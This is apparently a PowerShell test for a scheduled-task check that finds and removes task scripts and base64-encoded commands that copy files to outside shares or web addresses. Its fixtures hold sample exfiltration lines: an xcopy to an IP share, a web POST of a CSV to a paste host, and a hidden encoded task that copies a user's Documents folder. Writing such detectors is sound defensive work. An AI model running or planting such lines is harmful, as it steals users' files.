# Check of the TaskCopyOut finding of CP-Extras.ps1: the scripts scheduled tasks run (.cmd, .ps1) and their -EncodedCommand (UTF-16LE
# base64, decoded) are read line by line; a line that copies or sends files to a share or a web address is found with its host.
# The fix takes such a line out of the script (its line ends kept) or out of the encoded command; a host the README names stays,
# and without a README nothing is removed.
# Run: powershell -ExecutionPolicy Bypass -File .\tests\Test-ExtrasTaskCopyOut.ps1   (no admin rights, changes nothing)
param([string]$ExtrasFile = (Join-Path (Split-Path $PSScriptRoot) 'CP-Extras.ps1'))
. (Join-Path $PSScriptRoot 'Extras-Harness.ps1') -ExtrasFile $ExtrasFile
$d = 'C:\ExampleCo\Jobs'
function Enc([string]$t) { [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($t)) }
function Set-Files {
    $script:Files = @{
        "$d\nightly.cmd" = "@echo off`r`nrem copy to \\old\share is gone`r`nxcopy C:\ExampleCo\Data\*.xlsx \\203.0.113.9\drop\ /y`r`nrobocopy C:\ExampleCo\Data \\server1.example\backup /e`r`necho done`r`n"
        "$d\sync.ps1"    = "Copy-Item C:\ExampleCo\Data\a.csv C:\ExampleCo\Archive`nInvoke-WebRequest -Uri https://paste.example.net/up -Method Post -InFile C:\ExampleCo\Data\a.csv`n" }
    $script:Saved = @{}
    $script:Tasks = @(
        [pscustomobject]@{ TaskPath = '\'; TaskName = 'Nightly'; Actions = @([pscustomobject]@{ Execute = 'cmd.exe'; Arguments = "/c $d\nightly.cmd" }) },
        [pscustomobject]@{ TaskPath = '\ExampleCo\'; TaskName = 'Sync'; Actions = @([pscustomobject]@{ Execute = 'powershell.exe'; Arguments = "-NoProfile -File $d\sync.ps1" }) },
        [pscustomobject]@{ TaskPath = '\'; TaskName = 'Hidden'; Actions = @([pscustomobject]@{ Execute = 'powershell.exe'; Arguments = "-w hidden -EncodedCommand $(Enc 'Get-Date | Out-File C:\ExampleCo\t.txt; Copy-Item C:\Users\alice\Documents\* \\files.example.org\in\ -Recurse')" }) }) }
function Get-ScheduledTask { [CmdletBinding()] param($TaskPath, $TaskName) if ($TaskName) { $script:Tasks | Where-Object { $_.TaskPath -eq $TaskPath -and $_.TaskName -eq $TaskName } } else { $script:Tasks } }
function Set-ScheduledTask { [CmdletBinding()] param($InputObject) $script:Did.Add("set task $($InputObject.TaskName)") }
function Test-Path { [CmdletBinding()] param([Parameter(Position = 0)]$Path, $LiteralPath) $script:Files.ContainsKey("$Path$LiteralPath") }
function Get-Content { [CmdletBinding()] param([Parameter(Position = 0)]$Path, $LiteralPath) "$($script:Files["$Path$LiteralPath"])" -split "`r?`n" }
function Copy-ExtraFile([string]$File) { "copy of $File" }
function Read-ExtraText([string]$Path) { [pscustomobject]@{ Text = $script:Files[$Path]; Encoding = [Text.Encoding]::ASCII } }
function Save-ExtraText([string]$File, [string]$Text, $Encoding) { $script:Saved[$File] = $Text }
$script:Readme = 'Backups go to server1.example every night.'
function Get-ReadmeText { $script:Readme }
try {
    Set-Files
    $f = @(Find-Extra 'TaskCopyOut')
    Check ($f.Count -eq 4) "four copy lines expected: $($f -join ' / ')"
    Check (@($f -match '203\.0\.113\.9$').Count -eq 1 -and @($f -match 'paste\.example\.net$').Count -eq 1 -and @($f -match 'files\.example\.org$').Count -eq 1) "a copy line or its host is missing: $($f -join ' / ')"
    Check (@($f -match 'server1\.example \[the README names it: kept\]').Count -eq 1) "the README's host is not shown as kept: $($f -join ' / ')"
    Check (-not @($f -match 'rem copy|Copy-Item C:\\ExampleCo\\Data\\a\.csv C:\\ExampleCo\\Archive')) "a comment or a local copy was found: $($f -join ' / ')"
    Repair-Extra 'TaskCopyOut'
    $n = $script:Saved["$d\nightly.cmd"]
    Check ($n -and $n -notmatch '203\.0\.113\.9' -and $n -match 'server1\.example' -and $n -match "`r`necho done") "nightly.cmd: the foreign copy not removed, the README's kept or line ends lost: $n"
    Check ($script:Saved["$d\sync.ps1"] -and $script:Saved["$d\sync.ps1"] -notmatch 'paste' -and $script:Saved["$d\sync.ps1"] -match 'Archive') "sync.ps1: the upload not removed: $($script:Saved["$d\sync.ps1"])"
    $a = $script:Tasks[2].Actions[0].Arguments -replace '^.*-EncodedCommand ', ''
    $t = [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($a))
    Check ((Test-Did '^set task Hidden$') -and $t -match 'Get-Date' -and $t -notmatch 'files\.example\.org') "the encoded command still copies or lost its other part: $t"
    Set-Files; $script:Readme = ''; Repair-Extra 'TaskCopyOut'
    Check (-not $script:Saved.Count -and (Test-Did '^! No README found')) 'without a README a line was removed'
} catch { $script:FailedChecks++; Write-Host "FAILED: $_" }
Complete-Test 'TaskCopyOut: task scripts and encoded commands that copy to a share or web address are found and cut; README hosts stay'
